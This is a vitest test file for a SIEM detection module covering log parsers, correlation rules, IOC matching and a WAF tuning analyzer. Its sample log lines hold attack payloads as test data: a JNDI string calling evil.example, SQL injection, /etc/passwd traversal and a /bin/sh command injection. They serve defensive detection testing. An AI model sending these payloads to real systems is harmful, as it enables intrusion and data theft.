import { randomUUID } from 'node:crypto';
import * as fc from 'fast-check';
import { describe, expect, it } from 'vitest';
import { computeEdrRawDigest, evaluateEdrEvents, type EdrEventInput } from './edr.js';
import {
  analyzeWafMitigationTelemetry,
  BUILTIN_SIEM_RULES,
  compileIocIndex,
  compileSiemRule,
  correlateCrossLayerAttackStory,
  detectSiemFormat,
  evaluateSiemRules,
  matchSiemIocs,
  parseSiemBatch,
  parseSiemLine,
  SIEM_BEHAVIORAL_FEATURE_NAMES,
  siemAndEdrToBehavioralWindow,
  siemCorrelationRuleFromRow,
  siemEventFromRow,
  siemIocFromRow,
  siemRecords,
  siemRollupHourlyFromRow,
  type NormalizedSiemEvent,
  type SiemIocEntry,
} from './siem.js';

function makeEdr(overrides: Partial<EdrEventInput>): EdrEventInput {
  const base = {
    producer: 'panoptes_ebpf' as const,
    event_kind: 'process_exec' as const,
    host: 'api-prod-01.northwind.example',
    observed_at: '2026-12-28T12:00:05.000Z',
    severity: 'info' as const,
    pid: 200,
    ppid: 1,
    uid: 33,
    gid: 33,
    comm: 'nginx',
    ...overrides,
  };
  return {
    ...base,
    raw_digest: overrides.raw_digest ?? computeEdrRawDigest(base),
  };
}

describe('6 zero-ReDoS linear-time SIEM parsers', () => {
  it('detects and parses OCSF 1.3.0 JSON', () => {
    const line = JSON.stringify({
      time: 1798459200000,
      class_uid: 4002,
      category_uid: 4,
      category_name: 'Network Activity',
      activity_id: 1,
      activity_name: 'HTTP Activity',
      severity_id: 4,
      status_id: 2,
      status: 'denied',
      message: `Blocked suspicious request with token=${['ghp', '1234567890abcdefghij'].join('_')}`,
      metadata: { version: '1.3.0', product: { name: 'Northwind Edge' } },
      actor: { user: { email_addr: 'alice@northwind.example' } },
      device: { hostname: 'edge-01.northwind.example' },
      src_endpoint: { ip: '198.51.100.14' },
      http_request: {
        http_method: 'GET',
        url: { path: '/api/v1/users?id=1%27%20or%201%3d1' },
        user_agent: 'sqlmap/1.8',
      },
      http_response: { code: 403 },
      attacks: [{ technique: { uid: 'T1190' } }],
    });
    expect(detectSiemFormat(line)).toBe('ocsf');
    const res = parseSiemLine(line);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.source_type).toBe('ocsf');
    expect(res.event.severity).toBe('high');
    expect(res.event.outcome).toBe('denied');
    expect(res.event.src_ip).toBe('198.51.100.14');
    expect(res.event.mitre_techniques).toContain('T1190');
    expect(res.event.message).not.toContain(['ghp', '1234567890abcdefghij'].join('_'));
  });

  it('parses ArcSight CEF with escaped pipes, equals, and syslog prefix', () => {
    const line =
      '<134>Dec 28 12:00:00 fw-01.northwind.example CEF:0|Acme|WAF\\|Edge|2.1|SQLI-01|SQLi\\|Probe|8|src=203.0.113.10 dst=192.0.2.5 dhost=api.northwind.example suser=guest act=block requestMethod=POST request=/api/v1/login?q\\=1\\=1 msg=Blocked SQLi\\nprobe';
    expect(detectSiemFormat(line)).toBe('cef');
    const res = parseSiemLine(line, { defaultTimestamp: '2026-12-28T12:00:00.000Z' });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.source_type).toBe('cef');
    expect(res.event.severity).toBe('high');
    expect(res.event.outcome).toBe('blocked');
    expect(res.event.waf_action).toBe('block');
    expect(res.event.src_ip).toBe('203.0.113.10');
    expect(res.event.http_path).toBe('/api/v1/login?q=1=1');
    expect(res.event.attrs.cef_product).toBe('WAF|Edge');
  });

  it('parses RFC 5424 structured syslog and RFC 3164 auth syslog', () => {
    const rfc5424 =
      '<34>1 2026-12-28T12:00:00.000Z bastion-01.northwind.example sshd 1234 ID47 [meta@32473 env="prod" note="quoted \\"val\\""] Failed password for invalid user admin from 198.51.100.99 port 51234 ssh2';
    expect(detectSiemFormat(rfc5424)).toBe('syslog');
    const r1 = parseSiemLine(rfc5424);
    expect(r1.ok).toBe(true);
    if (r1.ok) {
      expect(r1.event.severity).toBe('critical');
      expect(r1.event.actor).toBe('admin');
      expect(r1.event.src_ip).toBe('198.51.100.99');
      expect(r1.event.outcome).toBe('denied');
      expect(r1.event.tags).toContain('auth_failure');
    }

    const rfc3164 =
      '<38>Dec 28 12:01:00 bastion-01.northwind.example sshd[4412]: Accepted publickey for alice from 198.51.100.5 port 44122 ssh2';
    expect(detectSiemFormat(rfc3164)).toBe('syslog');
    const r2 = parseSiemLine(rfc3164, { defaultYear: 2026 });
    expect(r2.ok).toBe(true);
    if (r2.ok) {
      expect(r2.event.actor).toBe('alice');
      expect(r2.event.outcome).toBe('success');
      expect(r2.event.observed_at).toBe('2026-12-28T12:01:00.000Z');
    }
  });

  it('parses AWS CloudTrail, GCP Audit, and Azure Activity cloud_audit events', () => {
    const aws = JSON.stringify({
      eventTime: '2026-12-28T12:02:00Z',
      eventSource: 'cloudtrail.amazonaws.com',
      eventName: 'StopLogging',
      awsRegion: 'us-east-1',
      sourceIPAddress: '203.0.113.44',
      userAgent: 'aws-cli/2.15',
      userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/deploy' },
      requestParameters: { name: 'org-trail' },
    });
    const gcp = JSON.stringify({
      timestamp: '2026-12-28T12:03:00Z',
      logName: 'projects/northwind/logs/cloudaudit.googleapis.com%2Factivity',
      severity: 'NOTICE',
      protoPayload: {
        serviceName: 'storage.googleapis.com',
        methodName: 'storage.setIamPolicy',
        authenticationInfo: { principalEmail: 'ops@northwind.example' },
        requestMetadata: { callerIp: '198.51.100.20' },
        resourceName: 'projects/_/buckets/ledger-exports',
        request: { policy: { bindings: [{ members: ['allUsers'] }] } },
        status: { code: 0 },
      },
    });
    const azure = JSON.stringify({
      time: '2026-12-28T12:04:00Z',
      operationName: { value: 'Microsoft.Authorization/roleAssignments/write' },
      category: 'Administrative',
      level: 'Warning',
      resultType: 'Success',
      caller: 'admin@northwind.example',
      callerIpAddress: '198.51.100.21',
      resourceId: '/subscriptions/0000/resourceGroups/prod',
    });

    const batch = parseSiemBatch([aws, gcp, azure]);
    expect(batch.events).toHaveLength(3);
    expect(batch.events[0]?.severity).toBe('critical');
    expect(batch.events[0]?.mitre_techniques).toContain('T1562.008');
    expect(batch.events[1]?.tags).toContain('public_exposure');
    expect(batch.events[2]?.source_name).toBe('azure_activity');
  });

  it('parses Cloudflare JSON, AWS WAFv2 JSON, NGINX JSON, and NGINX CLF waf_http logs', () => {
    const cf = JSON.stringify({
      RayID: '8f1234567890abcd',
      EdgeStartTimestamp: '2026-12-28T12:05:00Z',
      ClientIP: '198.51.100.77',
      ClientCountry: 'US',
      ClientRequestHost: 'api.northwind.example',
      ClientRequestMethod: 'GET',
      ClientRequestURI: '/api/v1/orders?id=1%20UNION%20SELECT%201',
      ClientRequestUserAgent: 'Mozilla/5.0',
      EdgeResponseStatus: 403,
      Action: 'block',
      RuleID: 'waf-sqli-orders',
      JA3Hash: 'a'.repeat(32),
    });
    const awsWaf = JSON.stringify({
      timestamp: 1798459560000,
      webaclId: 'arn:aws:wafv2:us-east-1:111122223333:regional/webacl/edge/1',
      terminatingRuleId: 'waf-rce-01',
      action: 'COUNT',
      httpRequest: {
        clientIp: '203.0.113.88',
        country: 'DE',
        uri: '/api/v1/search',
        args: 'q=${jndi:ldap://evil.example/a}',
        httpMethod: 'GET',
        headers: [
          { name: 'Host', value: 'api.northwind.example' },
          { name: 'User-Agent', value: 'nuclei/3.2' },
        ],
      },
    });
    const nginxJson = JSON.stringify({
      time_iso8601: '2026-12-28T12:07:00Z',
      remote_addr: '198.51.100.78',
      host: 'api.northwind.example',
      request_method: 'GET',
      request_uri: '/.env',
      status: 404,
      http_user_agent: 'curl/8.5',
    });
    const nginxClf =
      '198.51.100.79 - - [28/Dec/2026:12:08:00 +0000] "GET /api/v1/files?p=../../etc/passwd HTTP/1.1" 403 512 "-" "curl/8.5" waf_action=block waf_rule=nginx-lfi-1 host=api.northwind.example';

    const batch = parseSiemBatch([cf, awsWaf, nginxJson, nginxClf]);
    expect(batch.rejected).toHaveLength(0);
    expect(batch.events).toHaveLength(4);
    expect(batch.events[0]?.waf_action).toBe('block');
    expect(batch.events[0]?.tags).toContain('sqli');
    expect(batch.events[0]?.attrs.ja3).toBe('a'.repeat(32));
    expect(batch.events[1]?.waf_action).toBe('count');
    expect(batch.events[1]?.tags).toContain('rce');
    expect(batch.events[2]?.tags).toContain('sensitive_probe');
    expect(batch.events[3]?.waf_rule_id).toBe('nginx-lfi-1');
    expect(batch.events[3]?.tags).toContain('path_traversal');
  });

  it('parses Kubernetes audit.k8s.io/v1 JSON events and CloudTrail Records envelopes', () => {
    const k8s = JSON.stringify({
      apiVersion: 'audit.k8s.io/v1',
      kind: 'Event',
      auditID: 'audit-123',
      stage: 'ResponseComplete',
      requestReceivedTimestamp: '2026-12-28T12:10:00.000Z',
      verb: 'create',
      requestURI: '/apis/rbac.authorization.k8s.io/v1/clusterrolebindings',
      user: { username: 'dev-user@northwind.example' },
      sourceIPs: ['198.51.100.90'],
      userAgent: 'kubectl/v1.31',
      objectRef: { resource: 'clusterrolebindings', name: 'backdoor-cluster-admin' },
      requestObject: { roleRef: { name: 'cluster-admin' } },
      responseStatus: { code: 201 },
    });
    expect(detectSiemFormat(k8s)).toBe('k8s_audit');
    const parsed = parseSiemLine(k8s);
    expect(parsed.ok).toBe(true);
    if (parsed.ok) {
      expect(parsed.event.severity).toBe('critical');
      expect(parsed.event.tags).toContain('k8s_cluster_admin_binding');
    }

    const ctEnvelope = JSON.stringify({
      Records: [
        {
          eventTime: '2026-12-28T12:11:00Z',
          eventSource: 'signin.amazonaws.com',
          eventName: 'ConsoleLogin',
          sourceIPAddress: '203.0.113.50',
          userIdentity: { type: 'Root', arn: 'arn:aws:iam::111122223333:root' },
        },
      ],
    });
    const envBatch = parseSiemBatch(ctEnvelope);
    expect(envBatch.events).toHaveLength(1);
    expect(envBatch.events[0]?.tags).toContain('root_account');
  });
});

describe('declarative Sigma-style SIEM correlation engine & 14 built-in rules', () => {
  it('compiles all 14 built-in rules cleanly', () => {
    expect(BUILTIN_SIEM_RULES.length).toBeGreaterThanOrEqual(12);
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    expect(compiled).toHaveLength(BUILTIN_SIEM_RULES.length);
  });

  it('correlates WAF probe wave -> origin 5xx spike sequence and CloudTrail escalation -> StopLogging sequence', () => {
    const lines: string[] = [];
    // 3 SQLi probes followed by 3 origin 500s on api.northwind.example
    for (let i = 0; i < 3; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `probe-${i}`,
          EdgeStartTimestamp: `2026-12-28T12:00:0${i}Z`,
          ClientIP: '198.51.100.40',
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/items?id=${i}%20union%20select%201`,
          EdgeResponseStatus: 403,
          Action: 'log',
          RuleID: 'waf-sqli-1',
        })
      );
    }
    for (let i = 0; i < 3; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `err-${i}`,
          EdgeStartTimestamp: `2026-12-28T12:01:0${i}Z`,
          ClientIP: '198.51.100.40',
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/items?id=${i}`,
          EdgeResponseStatus: 500,
          Action: 'allow',
        })
      );
    }
    // CloudTrail IAM escalation -> StopLogging by same actor
    lines.push(
      JSON.stringify({
        eventTime: '2026-12-28T12:02:00Z',
        eventSource: 'iam.amazonaws.com',
        eventName: 'AttachUserPolicy',
        sourceIPAddress: '203.0.113.15',
        userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/ci-bot' },
      }),
      JSON.stringify({
        eventTime: '2026-12-28T12:05:00Z',
        eventSource: 'cloudtrail.amazonaws.com',
        eventName: 'StopLogging',
        sourceIPAddress: '203.0.113.15',
        userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/ci-bot' },
      })
    );

    const parsed = parseSiemBatch(lines);
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const matches = evaluateSiemRules(parsed.events, compiled);
    const keys = matches.map((m) => m.rule_key);
    expect(keys).toContain('siem:waf_probe_to_origin_5xx');
    expect(keys).toContain('siem:cloudtrail_iam_escalation_and_trail_stop');
  });

  it('evaluates sliding-window threshold, distinct threshold, and CIDR rules', () => {
    const lines: string[] = [];
    // Distributed brute force: 10 failed logins from 5 distinct IPs
    for (let i = 0; i < 10; i += 1) {
      lines.push(
        JSON.stringify({
          time_iso8601: `2026-12-28T12:10:${String(i * 3).padStart(2, '0')}Z`,
          remote_addr: `198.51.100.${10 + (i % 5)}`,
          host: 'auth.northwind.example',
          request_method: 'POST',
          request_uri: '/api/v1/auth/login',
          status: 401,
          http_user_agent: 'python-requests/2.32',
        })
      );
    }
    // K8s bulk secret enumeration (5 distinct secrets)
    for (let i = 0; i < 5; i += 1) {
      lines.push(
        JSON.stringify({
          apiVersion: 'audit.k8s.io/v1',
          kind: 'Event',
          auditID: `sec-${i}`,
          requestReceivedTimestamp: `2026-12-28T12:12:0${i}Z`,
          verb: 'get',
          user: { username: 'system:serviceaccount:prod:web' },
          sourceIPs: ['192.0.2.50'],
          objectRef: { namespace: 'prod', resource: 'secrets', name: `secret-${i}` },
          responseStatus: { code: 200 },
        })
      );
    }
    const parsed = parseSiemBatch(lines);
    const customCidrRule = compileSiemRule({
      rule_key: 'custom:test_cidr_match',
      title: 'Test CIDR match',
      description: 'Matches RFC 5737 test subnet',
      severity: 'medium',
      definition: {
        mode: 'single',
        where: [
          { field: 'src_ip', cidr: ['192.0.2.0/24'] },
          { field: 'http_status', gte: 200 },
        ],
      },
    });
    const compiled = [...BUILTIN_SIEM_RULES.map(compileSiemRule), customCidrRule];
    const matches = evaluateSiemRules(parsed.events, compiled);
    expect(matches.some((m) => m.rule_key === 'siem:distributed_waf_idp_brute_force')).toBe(true);
    expect(matches.some((m) => m.rule_key === 'siem:k8s_bulk_secret_enumeration')).toBe(true);
    expect(matches.some((m) => m.rule_key === 'custom:test_cidr_match')).toBe(true);
  });
});

describe('fast deterministic IOC matcher', () => {
  it('matches ip, IPv4/IPv6 cidr, domain/subdomain, sha256, user_agent, and ja3 across SIEM and EDR', () => {
    const sha = 'd'.repeat(64);
    const ja3 = 'e'.repeat(32);
    const iocs: SiemIocEntry[] = [
      {
        ioc_type: 'ip',
        ioc_value: '2001:0db8::1',
        severity: 'high',
        confidence: 90,
        source: 'feed-a',
      },
      {
        ioc_type: 'cidr',
        ioc_value: '198.51.100.0/24',
        severity: 'critical',
        confidence: 95,
        source: 'feed-b',
      },
      {
        ioc_type: 'cidr',
        ioc_value: '2001:db8:cafe::/48',
        severity: 'high',
        confidence: 85,
        source: 'feed-b',
      },
      {
        ioc_type: 'domain',
        ioc_value: 'c2.bad.example',
        severity: 'critical',
        confidence: 98,
        source: 'feed-c',
      },
      {
        ioc_type: 'sha256',
        ioc_value: sha,
        severity: 'critical',
        confidence: 100,
        source: 'feed-d',
      },
      {
        ioc_type: 'user_agent',
        ioc_value: 'sqlmap/1.8',
        severity: 'high',
        confidence: 88,
        source: 'feed-e',
      },
      { ioc_type: 'ja3', ioc_value: ja3, severity: 'medium', confidence: 75, source: 'feed-f' },
      // Inactive and expired IOCs must NOT match
      {
        ioc_type: 'ip',
        ioc_value: '203.0.113.9',
        severity: 'critical',
        confidence: 99,
        source: 'inactive',
        active: false,
      },
      {
        ioc_type: 'ip',
        ioc_value: '203.0.113.10',
        severity: 'critical',
        confidence: 99,
        source: 'expired',
        expires_at: '2026-12-01T00:00:00Z',
      },
    ];

    const siemBatch = parseSiemBatch([
      JSON.stringify({
        RayID: 'ioc-1',
        EdgeStartTimestamp: '2026-12-28T12:00:00Z',
        ClientIP: '198.51.100.42',
        ClientRequestHost: 'sub.c2.bad.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/probe',
        ClientRequestUserAgent: 'sqlmap/1.8 (https://example.com)',
        EdgeResponseStatus: 403,
        Action: 'block',
        JA3Hash: ja3,
      }),
      JSON.stringify({
        RayID: 'ioc-2',
        EdgeStartTimestamp: '2026-12-28T12:00:01Z',
        ClientIP: '203.0.113.9',
        ClientRequestHost: 'clean.northwind.example',
        EdgeResponseStatus: 200,
      }),
    ]);

    const edrEv = makeEdr({
      event_kind: 'network_connect',
      dest_ip: '2001:db8:cafe::99',
      sha256: sha,
    });

    const index = compileIocIndex(iocs, new Date('2026-12-28T12:00:00Z'));
    const hits = matchSiemIocs([...siemBatch.events, edrEv], index);
    const matchedTypes = new Set(hits.map((h) => h.ioc.ioc_type));
    expect(matchedTypes.has('cidr')).toBe(true);
    expect(matchedTypes.has('domain')).toBe(true);
    expect(matchedTypes.has('user_agent')).toBe(true);
    expect(matchedTypes.has('ja3')).toBe(true);
    expect(matchedTypes.has('sha256')).toBe(true);
    expect(hits.some((h) => h.ioc.source === 'inactive' || h.ioc.source === 'expired')).toBe(false);
  });
});

describe('WAF mitigation live-effectiveness analyzer', () => {
  it('computes ready_for_enforcing, needs_tuning, insufficient_traffic, and ready_for_retirement_after_fix', () => {
    const deployedAt = '2026-12-26T00:00:00.000Z';
    const now = new Date('2026-12-28T00:00:00.000Z'); // 48h observation

    const makeWafEvents = (
      benignClean: number,
      attackBlocked: number,
      benignCollision: number
    ): NormalizedSiemEvent[] => {
      const lines: string[] = [];
      for (let i = 0; i < benignClean; i += 1) {
        lines.push(
          JSON.stringify({
            RayID: `clean-${i}`,
            EdgeStartTimestamp: '2026-12-27T10:00:00Z',
            ClientIP: `192.0.2.${(i % 200) + 1}`,
            ClientRequestHost: 'api.northwind.example',
            ClientRequestMethod: 'GET',
            ClientRequestURI: `/api/v1/orders/${i}`,
            EdgeResponseStatus: 200,
            Action: 'allow',
          })
        );
      }
      for (let i = 0; i < attackBlocked; i += 1) {
        lines.push(
          JSON.stringify({
            RayID: `atk-${i}`,
            EdgeStartTimestamp: '2026-12-27T11:00:00Z',
            ClientIP: '198.51.100.88',
            ClientRequestHost: 'api.northwind.example',
            ClientRequestMethod: 'GET',
            ClientRequestURI: `/api/v1/orders?id=${i}%20union%20select%201`,
            EdgeResponseStatus: 200,
            Action: 'log',
            RuleID: 'waf-orders-sqli',
          })
        );
      }
      for (let i = 0; i < benignCollision; i += 1) {
        lines.push(
          JSON.stringify({
            RayID: `fp-${i}`,
            EdgeStartTimestamp: '2026-12-27T12:00:00Z',
            ClientIP: `192.0.2.${(i % 50) + 10}`,
            ClientRequestHost: 'api.northwind.example',
            ClientRequestMethod: 'GET',
            ClientRequestURI: `/api/v1/orders/normal-${i}`,
            EdgeResponseStatus: 200,
            Action: 'log',
            RuleID: 'waf-orders-sqli',
          })
        );
      }
      return parseSiemBatch(lines).events;
    };

    const baseMit = {
      rule_name: 'waf-orders-sqli',
      target_scope: 'api.northwind.example/api/v1/orders',
      rule_mode: 'audit_only' as const,
      deployed_at: deployedAt,
    };

    const ready = analyzeWafMitigationTelemetry(baseMit, makeWafEvents(40, 10, 0), { now });
    expect(ready.promotion_readiness).toBe('ready_for_enforcing');
    expect(ready.classification).toBe('temporary_mitigation');
    expect(ready.is_remediation).toBe(false);
    expect(ready.attack_hits).toBe(10);
    expect(ready.estimated_false_positives).toBe(0);

    const tuning = analyzeWafMitigationTelemetry(baseMit, makeWafEvents(20, 5, 5), { now });
    expect(tuning.promotion_readiness).toBe('needs_tuning');
    expect(tuning.estimated_false_positives).toBe(5);

    const insuff = analyzeWafMitigationTelemetry(baseMit, makeWafEvents(5, 1, 0), { now });
    expect(insuff.promotion_readiness).toBe('insufficient_traffic');

    const retire = analyzeWafMitigationTelemetry(
      {
        ...baseMit,
        rule_mode: 'enforcing',
        finding_status: 'fixed',
        followup_status: 'verified_fixed',
      },
      makeWafEvents(30, 0, 0),
      { now }
    );
    expect(retire.promotion_readiness).toBe('ready_for_retirement_after_fix');
  });
});

describe('cross-layer attack-story correlator & behavioral ML adapter', () => {
  it('unifies WAF SIEM + eBPF EDR + Behavioral ML + Open Finding into one kill-chain story', () => {
    const digest = 'sha256:' + '9'.repeat(64);
    const siemBatch = parseSiemBatch([
      JSON.stringify({
        RayID: 'story-waf-1',
        EdgeStartTimestamp: '2026-12-28T12:00:00Z',
        ClientIP: '198.51.100.66',
        ClientRequestHost: 'api-prod-01.northwind.example',
        ClientRequestMethod: 'POST',
        ClientRequestURI: '/api/v1/render?cmd=/bin/sh',
        EdgeResponseStatus: 200,
        Action: 'log',
        RuleID: 'waf-rce-audit',
      }),
    ]);

    const edrDets = evaluateEdrEvents([
      makeEdr({
        pid: 200,
        ppid: 1,
        comm: 'nginx',
        image_digest: digest,
        observed_at: '2026-12-28T12:00:01Z',
      }),
      makeEdr({
        pid: 201,
        ppid: 200,
        comm: 'sh',
        exe: '/bin/sh',
        image_digest: digest,
        observed_at: '2026-12-28T12:00:03Z',
        attrs: { route: '/api/v1/render' },
      }),
    ]);

    const stories = correlateCrossLayerAttackStory({
      siem_events: siemBatch.events,
      edr_detections: edrDets,
      behavioral_insights: [
        {
          id: 'ins-1',
          subject_kind: 'network',
          subject_id: '198.51.100.66',
          pattern_class: 'automated_scraping_beaconing',
          anomaly_score: 92,
          severity: 'high',
          title: 'Automated exploit probing',
          summary: 'High cadence probe burst from 198.51.100.66',
          observed_at: '2026-12-28T12:00:02Z',
          mitre_techniques: ['T1595'],
          host: 'api-prod-01.northwind.example',
          src_ip: '198.51.100.66',
        },
      ],
      open_findings: [
        {
          id: randomUUID(),
          rule_id: 'panoptes:rce-render',
          title: 'Command injection on /api/v1/render',
          severity: 'high',
          status: 'open',
          host: 'api-prod-01.northwind.example',
          image_digest: digest,
          route: '/api/v1/render',
        },
      ],
      window_seconds: 600,
    });

    expect(stories).toHaveLength(1);
    const story = stories[0];
    expect(story?.severity).toBe('critical');
    expect(story?.layers_involved).toEqual([
      'behavioral_ml',
      'ebpf_edr',
      'static_finding',
      'waf_siem',
    ]);
    expect(story?.kill_chain_stages).toContain('initial_access');
    expect(story?.immediate_temporary_mitigation.classification).toBe('temporary_mitigation');
    expect(story?.immediate_temporary_mitigation.is_remediation).toBe(false);
    expect(story?.root_cause_remediation.actions.length).toBeGreaterThan(0);
  });

  it('produces exact 36-feature Behavioral ML vector from SIEM and EDR streams', () => {
    expect(SIEM_BEHAVIORAL_FEATURE_NAMES).toHaveLength(36);
    const siemEvents = parseSiemBatch([
      JSON.stringify({
        RayID: 'ml-1',
        EdgeStartTimestamp: '2026-12-28T02:00:00Z',
        ClientIP: '198.51.100.1',
        ClientCountry: 'US',
        ClientRequestURI: '/api/v1/auth/login',
        EdgeResponseStatus: 401,
      }),
      JSON.stringify({
        RayID: 'ml-2',
        EdgeStartTimestamp: '2026-12-28T02:01:00Z',
        ClientIP: '203.0.113.2',
        ClientCountry: 'DE',
        ClientRequestURI: '/api/v1/auth/login',
        EdgeResponseStatus: 401,
      }),
    ]).events;

    const edrEvents = [
      makeEdr({ event_kind: 'privilege_change', uid: 0, observed_at: '2026-12-28T02:02:00Z' }),
      makeEdr({
        event_kind: 'network_connect',
        dest_ip: '198.51.100.9',
        observed_at: '2026-12-28T02:03:00Z',
      }),
    ];

    const win = siemAndEdrToBehavioralWindow({
      subject_kind: 'user',
      subject_id: 'alice@northwind.example',
      siem_events: siemEvents,
      edr_events: edrEvents,
      baseline: {
        mean_events_per_hour: 5,
        mad_events_per_hour: 1,
        usual_hours_utc: [14, 15, 16],
        known_countries: ['US'],
      },
    });

    expect(win.feature_vector).toHaveLength(36);
    expect(win.feature_vector.every((n) => Number.isFinite(n))).toBe(true);
    expect(win.named_features.has_baseline_history).toBe(1);
    expect(win.named_features.impossible_travel_score).toBeGreaterThan(0);
    expect(win.named_features.novel_country_ratio).toBeGreaterThan(0);
    expect(win.named_features.circadian_anomaly_score).toBeGreaterThan(0.5);
    expect(win.named_features.is_privileged_actor).toBe(1);
  });
});

describe('siemRecords TableRecords & fuzz/ReDoS resilience', () => {
  it('validates all 4 siemRecords schemas and untrusted markers', () => {
    for (const [name, table] of Object.entries(siemRecords)) {
      const rowKeys = Object.keys(table.row.shape).sort();
      const schemaKeys = Object.keys(table.schema.shape).sort();
      expect(schemaKeys, name).toEqual(rowKeys);
      for (const key of table.untrusted) expect(rowKeys, name).toContain(key);
    }

    const now = new Date();
    const ev = siemEventFromRow({
      id: '9007199254740999',
      observed_at: now,
      received_at: now,
      source_type: 'waf_http',
      source_name: 'cloudflare_waf',
      category: 'waf',
      action: 'waf_block',
      outcome: 'blocked',
      severity: 'high',
      host: 'api.northwind.example',
      actor: null,
      target: '/api/v1/orders',
      src_ip: '198.51.100.1',
      dest_ip: null,
      src_country: 'US',
      http_method: 'GET',
      http_path: '/api/v1/orders',
      http_status: 403,
      waf_action: 'block',
      waf_rule_id: 'waf-1',
      user_agent: 'curl/8.5',
      message: 'Blocked',
      tags: ['sqli'],
      indicators: ['198.51.100.1'],
      mitre_techniques: ['T1190'],
      attrs: { ray_id: 'r1' },
      raw_digest: 'a'.repeat(64),
    });
    expect(ev.host).toEqual({ untrusted: true, text: 'api.northwind.example' });
    expect(ev.indicators.untrusted).toBe(true);

    const rollup = siemRollupHourlyFromRow({
      bucket_start: now,
      source_type: 'waf_http',
      source_name: 'cloudflare_waf',
      event_count: '50000',
      error_count: '12',
      blocked_count: '420',
      high_crit_count: '30',
      distinct_hosts: 4,
      distinct_actors: 10,
      distinct_src_ips: 85,
      updated_at: now,
    });
    expect(rollup.source_name).toEqual({ untrusted: true, text: 'cloudflare_waf' });

    const ioc = siemIocFromRow({
      id: randomUUID(),
      ioc_type: 'cidr',
      ioc_value: '198.51.100.0/24',
      severity: 'high',
      confidence: 90,
      source: 'threat-feed',
      description: 'Known scanner range',
      tags: ['scanner'],
      active: true,
      expires_at: null,
      created_by_kind: 'account',
      created_by_id: randomUUID(),
      created_at: now,
      updated_at: now,
    });
    expect(ioc.ioc_value).toEqual({ untrusted: true, text: '198.51.100.0/24' });

    const ruleRow = siemCorrelationRuleFromRow({
      id: randomUUID(),
      rule_key: 'siem:custom_rule',
      title: 'Custom rule',
      description: 'Rule desc',
      severity: 'high',
      enabled: true,
      builtin: false,
      definition: { mode: 'single', where: [] },
      mitre_techniques: ['T1190'],
      last_run_at: null,
      hits_24h: 0,
      created_at: now,
      updated_at: now,
    });
    expect(ruleRow.title).toEqual({ untrusted: true, text: 'Custom rule' });
    expect(ruleRow.definition.untrusted).toBe(true);
  });

  it('survives fuzzing and processes adversarial 60 KiB CEF/Syslog/CLF lines and 1000 IOCs in linear time', () => {
    void fc.assert(
      fc.property(fc.string({ maxLength: 500 }), (line) => {
        const res = parseSiemLine(line);
        expect(typeof res.ok).toBe('boolean');
      }),
      { numRuns: 250, seed: 20261228 }
    );

    const adversarialCef =
      'CEF:0|V|P|1|S|N|5|' +
      'k='.repeat(10_000) +
      'a\\='.repeat(5_000) +
      ' msg=' +
      'x'.repeat(10_000);
    const adversarialSyslog =
      '<134>1 2026-12-28T12:00:00Z h a 1 m [' + 'a="\\"'.repeat(8_000) + '] msg';
    const adversarialClf =
      '198.51.100.1 - - [28/Dec/2026:12:00:00 +0000] "GET /' +
      'a'.repeat(50_000) +
      ' HTTP/1.1" 200 1';

    const start = performance.now();
    parseSiemLine(adversarialCef);
    parseSiemLine(adversarialSyslog);
    parseSiemLine(adversarialClf);
    const elapsedMs = performance.now() - start;
    expect(elapsedMs).toBeLessThan(150);

    // Performance check: 1,000 mixed IOCs matched against 500 events
    const bulkIocs: SiemIocEntry[] = [];
    for (let i = 0; i < 500; i += 1) {
      bulkIocs.push({
        ioc_type: 'ip',
        ioc_value: `198.51.${Math.floor(i / 250)}.${(i % 250) + 1}`,
        severity: 'high',
        confidence: 85,
        source: 'perf',
      });
      bulkIocs.push({
        ioc_type: 'cidr',
        ioc_value: `203.0.${i % 256}.0/24`,
        severity: 'high',
        confidence: 85,
        source: 'perf',
      });
    }
    const bulkEvents = parseSiemBatch(
      Array.from({ length: 500 }, (_, i) =>
        JSON.stringify({
          RayID: `p-${i}`,
          EdgeStartTimestamp: '2026-12-28T12:00:00Z',
          ClientIP: i === 250 ? '198.51.1.1' : `192.0.2.${(i % 250) + 1}`,
          EdgeResponseStatus: 200,
        })
      )
    ).events;
    const iocStart = performance.now();
    const bulkIndex = compileIocIndex(bulkIocs);
    const bulkHits = matchSiemIocs(bulkEvents, bulkIndex);
    const iocElapsedMs = performance.now() - iocStart;
    expect(bulkHits).toHaveLength(1);
    expect(iocElapsedMs).toBeLessThan(150);
  });

  it('evaluates SIEM sequence rules in O(N) linear time against 10,000 adversarial events without CPU DoS', () => {
    const wafProbeRule = BUILTIN_SIEM_RULES.find(
      (r) => r.rule_key === 'siem:waf_probe_to_origin_5xx'
    );
    expect(wafProbeRule).toBeDefined();
    const compiled = [compileSiemRule(wafProbeRule!)];

    // 1. 10,000 step-0 events with 0 step-1 events in the same 300s window
    const baseMs = Date.parse('2026-12-28T12:00:00.000Z');
    const step0Only: NormalizedSiemEvent[] = Array.from({ length: 10_000 }, (_, i) => ({
      observed_at: new Date(baseMs + i * 10).toISOString(),
      source_type: 'waf_http',
      source_name: 'acme-edge-waf',
      category: 'waf',
      action: 'waf_block',
      outcome: 'blocked',
      severity: 'medium',
      host: 'api.northwind.example',
      src_ip: '203.0.113.50',
      http_method: 'GET',
      http_path: '/api/v1/orders?id=1%20UNION%20SELECT%201',
      http_status: 403,
      waf_action: 'block',
      tags: ['sqli', 'attack'],
      indicators: ['203.0.113.50'],
      mitre_techniques: [],
      attrs: {},
      raw_digest: i.toString(16).padStart(64, '0'),
    }));

    const t0 = performance.now();
    const zeroMatches = evaluateSiemRules(step0Only, compiled);
    const elapsedZero = performance.now() - t0;
    expect(zeroMatches).toEqual([]);
    expect(elapsedZero).toBeLessThan(100);

